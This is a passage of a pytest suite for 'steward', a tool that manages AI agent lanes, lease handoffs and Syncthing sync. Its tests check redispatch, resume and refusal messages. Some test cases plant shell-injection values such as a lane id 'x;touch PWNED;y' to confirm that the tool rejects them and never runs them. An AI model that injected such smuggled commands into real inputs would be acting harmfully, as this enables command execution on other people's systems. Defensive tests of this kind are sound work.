    release = release._replace(requests=tuple(pair for pair in expect.carry(project) if pair[0] == kept))
    resume_module._vouch(project, release)
    assert [each["id"] for each in expect.open_requests(project)] == [kept]
    assert steward("owner", "resolve", kept).returncode == 0
    resume_module._vouch(project, release)
    assert expect.open_requests(project) == []


def vouched(root, *starts):
    """As `steward resume` records what the lease's release it took over from vouched for: each of `starts`,
    a parked lane's `lane.started` data, by its lane id and digest."""
    parked = tuple((started["lane"], park.digested(started)) for started in starts)
    at = "2026-11-08T00:00:00Z"
    resume_module._vouch(root, lease.Lease("", "h", 1, "", at, at, parked=parked))


# How each case makes the parked lane, as root's start and park left it in the synced log and the lease's
# release vouched for it, other than one of them: its park a lane's own (`forged`), its start naming no agent
# of steward's (`malformed`), its park in root's form with no head steward writes (`unparked`), its brief not
# in the store yet (`unsynced`), a PR lane whose record names a branch that is not the PR's (`release`), no
# release vouching for it (`unvouched`), only a start other than the one it vouched for in the log
# (`unmatched`), a root-looking redispatch a lane wrote naming no lane id (`as`), its id none (`unnamed`), a
# lane's root-looking start before root's (`backdated`), and its branch pushed to since (`moved`)
REDISPATCHED = [
    *["live", "forged", "malformed", "unparked", "unsynced", "release"],
    *["unvouched", "unmatched", "as", "unnamed", "backdated", "moved"],
]


@pytest.mark.parametrize("state", REDISPATCHED)
def test_a_redispatch_starts_only_what_root_recorded_refusing_by_name_and_starting_nothing_else(lab, state):
    lane = "x;touch PWNED;y" if state == "unnamed" else "lane_01PARKED"
    branch, brief = "steward/parked", b"Carry on.\n"
    tip = git("rev-parse", "main", cwd=lab.origin)
    git("push", "--quiet", "origin", f"{tip}:refs/heads/{branch}", cwd=lab.seed)
    environ = dict(os.environ)
    stored = blobs.ref(brief) if state == "unsynced" else blobs.put(lab.root, brief)
    started = {"lane": lane, "kind": "author", "repo": "app", "backend": "plain", "branch": branch}
    agent = "sh" if state == "malformed" else "claude"
    started |= {"agent": agent, "spec": stored, "effort": "high"}
    started |= {"issue": 396, "base": "release"}  # a lane started from `release`, with no PR
    if state == "release":  # PR #7's branch is `feature`; `release` is at the head the lane was parked at
        git("push", "--quiet", "origin", f"{tip}:refs/heads/release", cwd=lab.seed)
        started |= {"pr": 7, "branch": "release", "base": None}
    # Names steward reads from root's start alone, which the new lane must not take from a lane's line
    other = {"spec": blobs.put(lab.root, b"Run this instead.\n"), "kind": "investigate", "effort": "low"}
    if state == "backdated":
        lanes.append(lab.root, lane, "lane.started", started | other, environ, by="root")
    lanes.append(lab.root, lane, "lane.started", started, environ, by="root")
    if state not in ("unvouched", "unnamed"):  # a lease carries lane ids alone
        vouched(lab.root, started | other if state == "unmatched" else started)
    if state != "live":
        lanes.append(lab.root, lane, "lane.retired", {}, environ, by="root")
        by = lanes.actor(lane) if state == "forged" else "root"
        parked = (
            {"head": "nope", "report": "y;touch PWNED"} if state == "unparked" else {"head": tip, **other}
        )
        lanes.append(lab.root, lane, "lane.parked", parked, environ, by=by)
    if state == "as":
        lanes.append(lab.root, lane, "lane.redispatched", {"as": "y;touch PWNED"}, environ, by="root")
    if state in ("moved", "backdated"):  # pushed to since it was parked
        git("commit", "--quiet", "--allow-empty", "-m", "since", cwd=lab.seed)
        git("push", "--quiet", "origin", f"HEAD:refs/heads/{branch}", cwd=lab.seed)
    moved = git("rev-parse", branch, cwd=lab.origin)
    try:
        said = steward("lane", "redispatch", lane, cwd=lab.root)
        assert said.returncode == 1 and said.stdout == ""
        assert lab.call(1) is None and len(logged(lab.root, "lane.redispatched")) == (state == "as")
        start = "start a lane for its work with `steward lane start`"
        follow = (
            "not parked, so nothing of it waits for a redispatch; follow it with `steward lane show "
            f"{lane}`, which shows the lane redispatched in its place too, and, for a lane parked on another "
            "machine, its park once Syncthing has brought it"
        )
        sha = stored.removeprefix(blobs.PREFIX)
        pr = git("rev-parse", "feature", cwd=lab.origin)
        refusal = {
            "live": f"lane {lane} is starting, {follow}",
            "forged": f"lane {lane} is retired, {follow}",
            "malformed": f"lane {lane}'s start in the log names what this steward does not start, so steward "
            "starts nothing from it; redispatch it with a steward that starts that kind and agent",
            "unparked": f"lane {lane}'s park in the log is not one steward writes, so steward takes no head "
            "from it; redispatch it with `--head <its branch's head>` once you have checked what that holds",
            "unsynced": f"lane {lane}'s brief cannot be read here: no blob {sha} in "
            f"{lab.root / 'state' / 'blobs'}; once Syncthing has brought it, redispatch the lane again",
            "release": "origin's branch has moved from the head the lane was parked at; redispatch it with "
            "`--head <its head now>` once you have checked what that holds. The branch: feature. Its head: "
            f"{pr}. The head: {tip}",
            "unvouched": f"lane {lane} is no lane this host's vouch record holds, which `steward resume` "
            "fills from the release it takes the lease over from, so steward starts nothing from it; run "
            "`steward resume` here until it finishes, which is safe again, then redispatch the lane again; "
            f"if that still refuses, no release vouched for it: {start}",
            "unmatched": f"lane {lane}'s brief cannot be read here: no `lane.started` in the log here is the "
            "start steward recorded of it; once Syncthing has brought it, redispatch the lane again",
            "as": f"lane {lane} is retired, {follow}",
            "unnamed": "steward redispatches only a lane id it writes, which this is not; name one that "
            "`steward now` lists. The id: 'x;touch PWNED;y'",
            "moved": "origin's branch has moved from the head the lane was parked at; redispatch it with "
            "`--head <its head now>` once you have checked what that holds. The branch: steward/parked. Its "
            f"head: {moved}. The head: {tip}",
            "backdated": "origin's branch has moved from the head the lane was parked at",
        }[state]
        # A lane id the log names that is none, if at all, only quoted
        assert refusal in said.stderr and "PWNED" not in said.stderr.replace("'x;touch PWNED;y'", "")
        # Nor does `lane show`, where the not-parked remedy sends the owner, name a lane or report from such
        # an event, but in its raw line, nor `steward now` a head
        if state in ("as", "unparked"):
            fields = "\n" + steward("lane", "show", lane, cwd=lab.root).stdout
            assert "\nredispatched_as: " not in fields and "\nreport_id: " not in fields
        if state == "unparked":
            listed = f"\n  {lane}  author  {branch}: steward lane redispatch {lane}\n"
            assert listed in steward("now", cwd=lab.root).stdout
        if state not in ("moved", "backdated", "unparked"):
            return
        # Named, it is the head the new lane works on, from root's start, whatever a lane's line before it
        # says: its brief after one preamble, its kind, issue, base and effort, and the model --model names
        redone = steward("lane", "redispatch", lane, "--head", moved, "--model", "m1", cwd=lab.root)
        assert redone.returncode == 0, redone.stderr
        call = lab.wait(lambda: lab.call(1), what="the redispatched lane's agent")
        assert git("rev-parse", "HEAD", cwd=call["cwd"]) == moved
        assert f"Your worktree is at {moved}, where it stopped." in call["stdin"]
        assert f"- Checkout: branch {branch} at {moved}, from origin/release\n" in call["stdin"]
        assert "what it found (no report)" in call["stdin"]
        assert "Carry on." in call["stdin"] and "Run this instead." not in call["stdin"]
        assert call["stdin"].count("# Redispatch of lane") == 1
        new = redone.stdout.strip()
        (again,) = [e["data"] for e in logged(lab.root, "lane.started") if e["subject"] == f"lane:{new}"]
        # Its brief alone, so a park and redispatch of it again gives it one preamble too
        assert (again["spec"], again["kind"], again["issue"], again["base"]) == (
            stored,
            "author",
            396,
            "release",
        )
        assert (again["model"], again["effort"]) == ("m1", "high")
        assert steward("lane", "retire", new, cwd=lab.root).returncode == 0
    finally:
        stop(lab)


# How each case uses the vouch for a parked lane, which starts one redispatch at most, whatever the log says
# after: a redispatch, its new lane retired, then a lane's own lines that make the old lane parked again, a
# start under its own actor and a park in root's form (`again`, probe R1), and a resume run again from the
# same release too (`resumed`); a redispatch cut off after it used the vouch, before its agent started
# (`cut`); a `lease take` after the resume that vouched for it (`taken`)
USES = ["again", "resumed", "cut", "taken"]


@pytest.mark.parametrize("case", USES)
def test_a_vouch_starts_one_redispatch_at_most_whatever_the_log_says_after(lab, monkeypatch, capsys, case):
    lane, branch = "lane_01PARKED", "steward/parked"
    tip = git("rev-parse", "main", cwd=lab.origin)
    git("push", "--quiet", "origin", f"{tip}:refs/heads/{branch}", cwd=lab.seed)
    environ = dict(os.environ)
    started = {"lane": lane, "kind": "author", "repo": "app", "backend": "plain", "branch": branch}
    started |= {"agent": "claude", "spec": blobs.put(lab.root, b"Carry on.\n")}
    lanes.append(lab.root, lane, "lane.started", started, environ, by="root")
    vouched(lab.root, started)
    lanes.append(lab.root, lane, "lane.retired", {}, environ, by="root")
    lanes.append(lab.root, lane, "lane.parked", {"head": tip}, environ, by="root")
    try:
        if case == "cut":

            def cut(backend, lane):
                raise dispatch.Refused("cut off")

            monkeypatch.setattr(laneaction.BACKENDS["plain"], "start", cut)
            monkeypatch.setattr(dispatch, "CHECKOUT", CHECKOUT)  # whose lane contract the brief holds
            monkeypatch.chdir(lab.root)
            assert cli.main(["lane", "redispatch", lane]) == 1
            assert ": cut off" in capsys.readouterr().err
        elif case == "taken":
            for action in ("release", "take"):
                assert steward("lease", action, cwd=lab.root).returncode == 0
        else:
            redone = steward("lane", "redispatch", lane, cwd=lab.root)
            assert redone.returncode == 0, redone.stderr
            new = redone.stdout.strip()
            lab.wait(lambda: lab.call(1), what="the redispatched lane's agent")
            assert steward("lane", "retire", new, cwd=lab.root).returncode == 0
            lanes.append(lab.root, lane, "lane.started", started, environ, by=lanes.actor(new))
            lanes.append(lab.root, lane, "lane.parked", {"head": tip}, environ, by="root")
            assert lanes.read(lab.root, lane).status == "parked"
            if case == "resumed":
                vouched(lab.root, started)
        said = steward("lane", "redispatch", lane, cwd=lab.root)
        assert said.returncode == 1 and said.stdout == ""
        if case == "taken":
            assert f"lane {lane} is no lane this host's vouch record holds" in said.stderr
        else:  # by what its start launched: a cut one none, so a lane started for its work runs it once
            used = lease.vouched(lab.root)[lane][1]
            follow = (
                f"its start launched no agent, so retire it with `steward lane retire {used}`, then start a "
                "lane for its work with `steward lane start`"
                if case == "cut"
                else f"it carries the work, so follow it with `steward lane show {used}`"
            )
            assert f"lane {lane} is redispatched already, as lane {used}; {follow}\n" in said.stderr
        assert lab.call(1 if case in ("cut", "taken") else 2) is None
    finally:
        stop(lab)


# Each write of `steward resume` that B12 adds, in order, by where a row cuts it off just after it
# (`helpers.cut`, at the call that makes the next write), as `REDISPATCH_CUTS`: the take's, which empties the
# vouch record and logs its event (`lease.take`, as `lease take` makes it), its push, and the vouch record
# filled from the release the take took over from (`_vouch`). Every write after them is B11's, which
# `test_a_resume_takes_over_a_root_handed_off_on_another_and_runs_again_safely` runs again
RESUME_CUTS = {
    "emptied": (lease, "_push"),
    "taken": (resume_module, "_vouch"),
    "vouched": (repositories, "make_root"),
}


@pytest.mark.parametrize("cut_at", RESUME_CUTS)
def test_a_resume_cut_off_after_any_write_of_its_take_or_vouch_is_finished_by_a_run_again(
    lab, syncthing, monkeypatch, capsys, cut_at
):
    lane, branch = "lane_01PARKED", "steward/parked"
    tip, environ = git("rev-parse", "main", cwd=lab.origin), dict(os.environ)
    started = {"lane": lane, "kind": "author", "repo": "app", "backend": "plain", "branch": branch}
    lanes.append(lab.root, lane, "lane.started", started, environ, by="root")
    lanes.append(lab.root, lane, "lane.retired", {}, environ, by="root")
    lanes.append(lab.root, lane, "lane.parked", {"head": tip}, environ, by="root")
    digest = park.digested(started)
    change(lab, host(lab.root), 1, released=True, parked=((lane, digest),))
    sync(lab)
    monkeypatch.chdir(lab.taker)
    with lease.vouching(lab.taker) as found:  # what an earlier lease of this host's vouched for
        found["lane_01EARLIER"] = ("ab" * 32, None)
    with monkeypatch.context() as patched:
        cut(patched, *RESUME_CUTS[cut_at])
        with pytest.raises(Cut):
            cli.main(["resume"])
    out = resume(capsys).out
    assert lease.vouched(lab.taker) == {lane: (digest, None)}
    assert f"parked: the lease's release vouches for {lane}\n" in out
    assert f"\n  {lane}  author  {branch} at {tip[:12]}: steward lane redispatch {lane}\n" in out
    assert commit(lab.origin)[1][2:4] == [f"host: {TAKER}", "epoch: 2"]


def _kind(kind):
    return lambda root, lane, event, *args, **kwargs: event == kind


# Each write of `lane redispatch`, in order, by where a row cuts it off just after it (`helpers.cut`, at the
# call that makes the next write): `(owner, name, when)`, and what a run again does there. Before the new
# lane's launch record nothing is written, and a run again starts it (`started`); after the record, and before
# the start used the vouch, so before any agent could start, it refuses, naming that lane, whose retire, then
# a redispatch again, starts it (`retire`); once the vouch is used, it refuses, naming the new lane: one that
# launched no agent to retire, then a `lane start` for the work, fail-closed (`unlaunched`), and one that
# did to follow, after it logs the `lane.redispatched` the start was cut off before (`follow`)
REDISPATCH_CUTS = {
    "nothing": (lanes, "write_record", lambda *args: True, "started"),
    "recorded": (laneaction.BACKENDS["plain"], "prepare", lambda *args: True, "retire"),
    "started": (lease, "vouching", lambda *args: True, "retire"),  # its tree made and its `lane.started`
    "vouched": (laneaction.BACKENDS["plain"], "start", lambda *args: True, "unlaunched"),
    "launched": (lanes, "append", _kind("lane.redispatched"), "follow"),
    "redispatched": (lanes, "append", _kind("expect.added"), "follow"),
}


@pytest.mark.parametrize("cut_at", REDISPATCH_CUTS)
def test_a_redispatch_cut_off_after_any_of_its_writes_is_finished_by_a_run_again_or_its_remedy(
    lab, monkeypatch, capsys, cut_at
):
    lane, branch = "lane_01PARKED", "steward/parked"
    tip = git("rev-parse", "main", cwd=lab.origin)
    git("push", "--quiet", "origin", f"{tip}:refs/heads/{branch}", cwd=lab.seed)
    environ = dict(os.environ)
    started = {"lane": lane, "kind": "author", "repo": "app", "backend": "plain", "branch": branch}
    started |= {"agent": "claude", "spec": blobs.put(lab.root, b"Carry on.\n")}
    lanes.append(lab.root, lane, "lane.started", started, environ, by="root")
    vouched(lab.root, started)
    lanes.append(lab.root, lane, "lane.retired", {}, environ, by="root")
    lanes.append(lab.root, lane, "lane.parked", {"head": tip}, environ, by="root")
    monkeypatch.setattr(dispatch, "CHECKOUT", CHECKOUT)  # whose lane contract the brief holds
    monkeypatch.chdir(lab.root)
    *where, then = REDISPATCH_CUTS[cut_at]
    try:
        with monkeypatch.context() as patched:
            cut(patched, *where)
            with pytest.raises(Cut):
                cli.main(["lane", "redispatch", lane])
        new = [other for other in lanes.records(lab.root) if other != lane]
        if cut_at == "launched":  # a redispatch logged by a lane, or naming another lane, logs none
            lanes.append(lab.root, lane, "lane.redispatched", {"as": new[0]}, environ, by=lanes.actor(new[0]))
            lanes.append(lab.root, lane, "lane.redispatched", {"as": "lane_01OTHER"}, environ, by="root")
        again = cli.main(["lane", "redispatch", lane])
        said = capsys.readouterr()
        if then == "started":
            assert again == 0 and not new
        else:
            assert again == 1 and len(new) == 1
        if then == "retire":
            assert said.err == (
                f"steward lane redispatch: lane {lane}'s redispatch as lane {new[0]} was cut off before it "
                "used the vouch, so before its agent could start (its launch record: launched false); retire "
                f"that lane with `steward lane retire {new[0]}`, then redispatch lane {lane} again\n"
            )
            assert lab.call(1) is None
            assert cli.main(["lane", "retire", new[0]]) == 0
            assert cli.main(["lane", "redispatch", lane]) == 0
        elif then == "unlaunched":
            assert (
                f"lane {lane} is redispatched already, as lane {new[0]}; its start launched no agent, so "
                f"retire it with `steward lane retire {new[0]}`, then start a lane for its work with "
                "`steward lane start`\n"
            ) in said.err
            assert lab.call(1) is None and cli.main(["lane", "retire", new[0]]) == 0
        elif then == "follow":
            assert (
                f"lane {lane} is redispatched already, as lane {new[0]}; it carries the work, so follow it "
                f"with `steward lane show {new[0]}`\n"
            ) in said.err
            redispatched = [
                event["data"]["as"]
                for event in logged(lab.root, "lane.redispatched")
                if event["actor"] == "root" and event["subject"] == f"lane:{lane}"
            ]
            assert redispatched.count(new[0]) == 1
        # The work runs once at most: one agent, of the one lane started for it, on its branch at its head
        if then != "unlaunched":
            call = lab.wait(lambda: lab.call(1), what="the redispatched lane's agent")
            assert git("rev-parse", "HEAD", cwd=call["cwd"]) == tip
            assert git("branch", "--show-current", cwd=call["cwd"]) == branch
        assert lab.call(2) is None
    finally:
        stop(lab)


def test_a_parked_gate_is_redispatched_as_a_gate_on_the_head_its_brief_names_alone(lab):
    lane, pr = "lane_01GATE", git("rev-parse", "refs/pull/7/head", cwd=lab.origin)
    environ = dict(os.environ)
    started = {"lane": lane, "kind": "gate", "repo": "app", "backend": "plain", "agent": "claude", "pr": 7}
    started |= {"head": pr, "spec": blobs.put(lab.root, b"Gate it.\n")}
    lanes.append(lab.root, lane, "lane.started", started, environ, by="root")
    lanes.append(lab.root, lane, "lane.retired", {}, environ, by="root")
    lanes.append(lab.root, lane, "lane.parked", {"head": pr}, environ, by="root")
    vouched(lab.root, started)
    try:
        said = steward("lane", "redispatch", lane, "--head", pr, cwd=lab.root)
        assert said.returncode == 2
        assert (
            f"--head is not for a gate: lane {lane}'s brief names the head it gates; to gate another head, "
            "start a gate with a brief of its own (`steward lane start --kind gate`)"
        ) in said.stderr
        git("commit", "--quiet", "--allow-empty", "-m", "since", cwd=lab.seed)
        git("push", "--quiet", "origin", "HEAD:refs/pull/7/head", cwd=lab.seed)
        said = steward("lane", "redispatch", lane, cwd=lab.root)
        assert said.returncode == 1
        assert (
            "PR #7 has moved from the head the gate was parked at, which its brief names; gate its head now "
            "with a brief of its own (`steward lane start --kind gate`). Its head: "
            f"{git('rev-parse', 'HEAD', cwd=lab.seed)}. The head: {pr}"
        ) in said.stderr
        assert lab.call(1) is None and not logged(lab.root, "lane.redispatched")
        git("update-ref", "refs/pull/7/head", pr, cwd=lab.origin)
        redone = steward("lane", "redispatch", lane, cwd=lab.root)
        assert redone.returncode == 0, redone.stderr
        call = lab.wait(lambda: lab.call(1), what="the redispatched gate's agent")
        assert git("rev-parse", "HEAD", cwd=call["cwd"]) == pr
        assert git("branch", "--show-current", cwd=call["cwd"]) == ""
        new = redone.stdout.strip()
        (again,) = [e["data"] for e in logged(lab.root, "lane.started") if e["subject"] == f"lane:{new}"]
        assert (again["kind"], again["pr"], again["head"]) == ("gate", 7, pr)
        assert steward("lane", "retire", new, cwd=lab.root).returncode == 0
    finally:
        stop(lab)


def test_a_parked_lane_leaves_the_remedy_for_a_moved_repository_open_to_its_own_redispatch(lab):
    # The owner moved app's git directory (`--separate-git-dir`) while a lane of app is parked: the
    # redispatch refuses, as every start once steward's links lead elsewhere, with a remedy the parked lane,
    # listed, does not block, as only a live lane does, and only the redispatch moves it on. Followed, the
    # redispatch starts the lane at its parked head (#429).
    lane, branch = "lane_01PARKED", "steward/parked"
    tip = git("rev-parse", "main", cwd=lab.origin)
    git("push", "--quiet", "origin", f"{tip}:refs/heads/{branch}", cwd=lab.seed)
    environ = dict(os.environ)
    started = {"lane": lane, "kind": "author", "repo": "app", "backend": "plain", "branch": branch}
    started |= {"agent": "claude", "spec": blobs.put(lab.root, b"Carry on.\n")}
    lanes.append(lab.root, lane, "lane.started", started, environ, by="root")
    lanes.append(lab.root, lane, "lane.retired", {}, environ, by="root")
    lanes.append(lab.root, lane, "lane.parked", {"head": tip}, environ, by="root")
    vouched(lab.root, started)
    own = lab.root / "local" / "git" / "app"
    dispatch.own_common(lab.source)  # as the lane's start made it
    (lab.source / ".git").rename(lab.tmp / "app-git")
    (lab.source / ".git").write_text(f"gitdir: {lab.tmp / 'app-git'}\n")
    try:
        said = steward("lane", "redispatch", lane, cwd=lab.root)
        remedy = (
            f"check that no lane of app is live and that no directory above {own}, from / down, is a link, "
            f"then delete {own}"
        )
        assert said.returncode == 1 and remedy in said.stderr, said.stderr
        assert steward("lane", "list", cwd=lab.root).stdout.split()[:3] == [lane, "author", "parked"]
        shutil.rmtree(own)
        redone = steward("lane", "redispatch", lane, cwd=lab.root)
        assert redone.returncode == 0, redone.stderr
        call = lab.wait(lambda: lab.call(1), what="the redispatched lane's agent")
        assert git("rev-parse", "HEAD", cwd=call["cwd"]) == tip
        assert steward("lane", "retire", redone.stdout.strip(), cwd=lab.root).returncode == 0
    finally:
        stop(lab)


def untaken(lab):
    """Nothing after the refusing step happened: origin's lease is still the lab's, and nothing is cloned."""
    return commit(lab.origin)[1][2] == f"host: {host(lab.root)}" and not (lab.taker / "src" / "app").exists()


def toml(lab, old, new):
    path = lab.taker / "project.toml"
    path.write_text(path.read_text().replace(old, new))


class Execed(Exception):
    """`os.execv`'s stand-in: the argv a resume ran itself again with, in place of this test's process."""


def test_a_resume_on_a_fresh_machine_runs_the_tools_own_install_past_its_doctor_s_fail_to_the_end(
    lab, launcher, taker, capfd
):
    # The tool's real `install` (#454): a fresh machine has never installed it for the project, so step 1 runs
    # it, and the doctor it ends with, on the project root of the tool's checkout (#646), FAILs here until
    # step 3 takes the lease. Its exit is install's own, so resume goes on to the end
    pushed(lab, {"install": (CHECKOUT / "install").read_text()}, "the real install")
    git("pull", "--quiet", "--ff-only", cwd=lab.tool)  # the tool as the owner cloned it, so no run again
    said = resume(capfd)
    assert "\nFAIL  lease " in said.out  # the doctor `install` ran, before step 3
    head = git("rev-parse", "HEAD", cwd=lab.tool)
    assert (taker / "local" / "installed").read_text() == f"{head}\n"
    assert said.out.endswith("resumed: this machine coordinates the project now\n")
    assert commit(lab.origin)[1][2:4] == [f"host: {TAKER}", "epoch: 2"]


@pytest.mark.parametrize("state", ["detached", "unknown", "diverged", "install", "pulled", "tagged", "tail"])
def test_a_resume_pulls_the_tool_and_installs_it_again_only_when_it_changed(
    lab, taker, capsys, monkeypatch, state
):
    def pushed(script):
        write_script(lab.tool_seed / "install", script)
        git("commit", "--quiet", "-am", "tool", cwd=lab.tool_seed)
        git("push", "--quiet", "origin", "HEAD:main", cwd=lab.tool_seed)
        return git("rev-parse", "HEAD", cwd=lab.tool_seed)

    broken = lab.tmp / "broken"
    if state == "detached":
        git("checkout", "--quiet", "--detach", cwd=lab.tool)
    elif state == "unknown":
        git("checkout", "--quiet", "-b", "mine", cwd=lab.tool)
    elif state == "diverged":
        pushed("exit 0")
        git("commit", "--quiet", "--allow-empty", "-m", "mine", cwd=lab.tool)
    elif state == "install":  # it fails until the cause outside the tool is gone, at the same commit
        broken.touch()
        pushed(f'[ -e "{broken}" ] && exit 3\ngit rev-parse HEAD >> "{lab.installs}"')
    elif state == "tagged":  # a tag of its branch's name: the branch is still `main`, never `heads/main`
        git("tag", "main", cwd=lab.tool)
        resume(capsys)
        assert installs(lab) == [git("rev-parse", "HEAD", cwd=lab.tool)]
        return
    elif state == "tail":  # a branch whose name ends in its branch's, ahead of it: never pulled, never run
        head = git("rev-parse", "HEAD", cwd=lab.tool)
        write_script(lab.tool_seed / "install", "exit 5")
        git("commit", "--quiet", "-am", "a lane's", cwd=lab.tool_seed)
        git("push", "--quiet", "origin", "HEAD:refs/heads/a/refs/heads/main", cwd=lab.tool_seed)
        monkeypatch.setattr(os, "execv", lambda *args: pytest.fail(f"ran again: {args}"))
        resume(capsys)
        assert git("rev-parse", "HEAD", cwd=lab.tool) == head and installs(lab) == [head]
        return
    if state == "pulled":
        resume(capsys)

        def execv(path, argv):
            raise Execed(path, argv)

        # Changed: installed, then run again from the start on the new code, before any other step, with the
        # same arguments, the owner's `--steal` and words too
        monkeypatch.setattr(os, "execv", execv)
        launcher = [sys.executable, str(lab.tool / "bin" / "steward"), "resume", "--project", str(taker)]
        for given in ([], ["--steal", "--reason", "the owner: it died"]):
            head = pushed(f'# a change {len(given)}\ngit rev-parse HEAD >> "{lab.installs}"')
            with pytest.raises(Execed) as execed:
                cli.main(["resume", *given])
            assert execed.value.args == (sys.executable, [*launcher, *given])
            assert git("rev-parse", "HEAD", cwd=lab.tool) == head and installs(lab)[-1] == head
            assert capsys.readouterr().out.endswith("tool: changed, so resume runs again on the new code\n")
        resume(capsys)  # the run on the new code: unchanged, no install and no run again
        assert len(installs(lab)) == 3
        monkeypatch.setattr(
            renewal_module, "_LOADED", []
        )  # another's merge came between this run's load and its look
        with pytest.raises(Execed):
            cli.main(["resume"])
        return
    said = resume(capsys, code=1).err
    tool = f"steward resume: {lab.tool}, the tool's own checkout,"
    again = "; `steward resume` again is safe"
    assert said == {
        "detached": f"{tool} is on no branch, so steward cannot tell what to pull; finish or abort a "
        "rebase or a bisect there, if one is under way; else keep its commits on a branch (`git branch "
        "<name>`), then switch back to the branch it followed (`git switch <branch>`)"
        f"{again}\n",
        "unknown": f"steward resume: origin has no branch of the name {lab.tool}'s is, so steward cannot "
        "tell what to pull; switch back to the branch it followed (`git switch <branch>`)"
        f"{again}. Its branch: mine\n",
        "install": f"steward resume: the tool's `install` exited 3; run {lab.tool / 'install'} and correct "
        f"what it says{again}\n",
    }.get(state, said)
    assert untaken(lab) and not installs(lab)
    if state == "diverged":
        assert said.startswith(f"{tool} cannot fast-forward to its branch on origin, for the cause git names")
        assert "then rebase onto origin's (`git pull --rebase`)" in said and ". Git said: " in said
    if state == "install":
        broken.unlink()
        resume(capsys)
        assert installs(lab) == [git("rev-parse", "HEAD", cwd=lab.tool)]


@pytest.mark.parametrize(
    "state",
    [
        *("vault", "copy", "needed", "stolen", "unneeded", "release", "steal", "offline", "unlooked"),
        *("paused", "own", "home", "home beside", "case"),
    ],
)
def test_a_resume_refuses_until_syncthing_has_brought_what_the_last_holder_left(
    lab, syncthing, taker, capsys, monkeypatch, state
):
    copy = "sync-conflict-20261106-120000-PEERPEE"
    if state == "vault":
        (taker / "vault").mkdir(exist_ok=True)
        (taker / "vault" / f"agents.{copy}.kdbx").write_bytes(b"kdbx")
    elif state == "copy":
        (taker / "memory" / f"notes.{copy}.md").write_text("theirs\n")
    elif state in ("needed", "stolen"):  # by pages: what this machine needs is on the second
        monkeypatch.setattr(resume_module, "PAGE", 2)
        syncthing.need = ["project/local/x", "project/src/app/y", "project/rules/new.md", "project/m.md"]
        if state == "stolen":  # held by a machine gone for good, whose files never came
            change(lab, OTHER, 2)
            syncthing.connected = False
    elif state == "unneeded":  # what this machine never needs of the root, and another project's
        syncthing.need = ["project/src/app/x", "project/local/y", "project/.DS_Store", "other/rules/z"]
        syncthing.need += [f"project/memory/n.{copy}.md", "project/node_modules/m", "project/state/a.db-wal"]
    elif state in ("release", "steal"):  # released by a push of steward's, whose event has not synced here
        change(lab, host(lab.root), 1, released=True, hlc="1777000000000-0000")
    elif state == "offline":
        syncthing.connected = False
    elif state == "unlooked":
        (taker / "memory" / "deep").mkdir()
        (taker / "memory" / "deep").chmod(0)
    elif state == "own":  # the root a Syncthing folder of its own, which reads no ~/Projects/.stignore
        syncthing.folders[0]["path"] = str(taker)
    elif state == "home":  # a folder around ~/Projects, which reads no ~/Projects/.stignore either
        syncthing.folders[0]["path"] = str(lab.projects.parent)
    elif state == "home beside":  # the same beside a ~/Projects folder, as the remedy once led to (#454)
        syncthing.folders.append({**syncthing.folders[0], "id": "home", "path": str(lab.projects.parent)})
    elif state == "case":  # a Mac's folder of the owner's, one directory with another device's root (#471)
        (lab.projects / "FreightClaims").mkdir()
        syncthing.browsed = json.dumps([{"name": "freightclaims"}, {"name": "project"}]).encode()
    else:
        syncthing.folders[0]["paused"] = True
    try:
        said = resume(
            capsys,
            *(["--steal", "--reason", "the owner: it died"] if state in ("steal", "stolen") else []),
            code=0 if state in ("unneeded", "steal", "stolen", "offline") else 1,
        )
    finally:
        if state == "unlooked":
            (taker / "memory" / "deep").chmod(0o755)
    holder, again = host(lab.root), "; `steward resume` again is safe"
    unbrought = f"Syncthing has not brought {holder}'s release of the lease (epoch 1) here yet, so what it"
    if state in ("unneeded", "steal", "stolen", "offline"):
        lost = "here, which this machine needs; taken over without it, by --steal\n"
        warned = {
            "stolen": f"WARN: sync: Syncthing has not brought {taker}/rules/new.md {lost}WARN: sync: "
            f"Syncthing has not brought {taker}/m.md {lost}",
            "unneeded": None,
            "steal": f"WARN: sync: {unbrought} wrote last may be missing; taken over without it, by "
            "--steal\n",
            "offline": "WARN: sync: peer shares the folder and is offline, so what it wrote since may not be "
            "here\n",
        }[state]
        assert warned is None or warned in said.out
        return
    steal = "only with the owner's explicit OK, `steward resume --steal --reason \"<the owner's words>\"`"
    expected = {
        "vault": "steward resume: a Syncthing conflict copy of the vault is there; merge it at your own "
        f"terminal with `keepassxc-cli merge -s {taker}/vault/agents.kdbx <the copy>`, and archive the copy"
        f"{again}. The copy: {taker}/vault/agents.{copy}.kdbx\n",
        "copy": "steward resume: a Syncthing conflict copy is there, as two machines wrote one file; merge "
        f"it into that file, then remove the copy{again}. The copy: {taker}/memory/notes.{copy}.md\n",
        "needed": f"steward resume: Syncthing has not brought {taker}/rules/new.md here yet, which this "
        "machine needs; wait until Syncthing has synced the folder, or, if the machine that holds it is gone "
        f"for good, {steal}{again}\n",
        "release": f"steward resume: {unbrought} wrote last may be missing; wait until it has synced, or, if "
        f"{holder} is gone for good, {steal}{again}\n",
        "unlooked": f"steward resume: steward cannot look at {taker}/memory/deep (Permission denied), so it "
        f"cannot tell what is there; make it readable by you{again}\n",
        "paused": f"steward resume: the Syncthing folder that holds {taker} is paused, so it syncs nothing; "
        f"resume it in Syncthing{again}\n",
        "own": f"steward resume: Syncthing folder projects at {taker} lies inside {lab.projects}, so it "
        f"never reads {lab.projects / '.stignore'}; remove it in Syncthing's GUI (steward changes no folder "
        f"of yours, and its files stay on disk), then run `steward init` at the root, which makes "
        f"{lab.projects} a folder of its own{again}\n",
        "case": f"steward resume: {lab.projects / 'FreightClaims'} differs from "
        f"{lab.projects / 'freightclaims'}, which another device has in the folder, only by case, and a "
        "case-insensitive disk, as a Mac's, holds the two as one entry, where Syncthing brings neither "
        f"beside the other and reports a case conflict; rename or move {lab.projects / 'FreightClaims'} out "
        f"of {lab.projects}{again}\n",
    }.get(state) or (
        f"steward resume: Syncthing folder {'home' if state == 'home beside' else 'projects'} at "
        f"{lab.projects.parent} may sync {lab.projects}, and reads no {lab.projects / '.stignore'}, so it "
        "would send what steward's block excludes; add the line /Projects to "
        f"{lab.projects.parent / '.stignore'} (steward changes no folder of yours), then run `steward init` "
        "at the root, which makes "
        f"{lab.projects} a folder of its own{again}\n"
    )
    assert said.err == expected
    assert untaken(lab) or state == "release"
    if state in ("own", "home", "home beside", "case"):  # before anything is made
        assert not (lab.projects / ".stignore").exists() and not (taker / "local" / "installed").exists()


@pytest.mark.parametrize("state", ["held", "steal", "bare"])
